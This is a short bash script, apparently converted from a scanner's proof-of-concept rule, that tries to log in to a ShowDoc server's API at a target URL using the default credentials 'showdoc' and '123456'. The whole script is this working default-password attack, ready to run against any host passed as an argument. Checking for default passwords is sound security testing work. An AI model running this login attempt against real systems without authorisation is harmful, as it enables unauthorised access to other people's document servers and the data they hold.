#!/bin/bash
# Converted from pocs\showdoc-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/server/index.php?s=/api/user/login" "username=showdoc&password=123456"
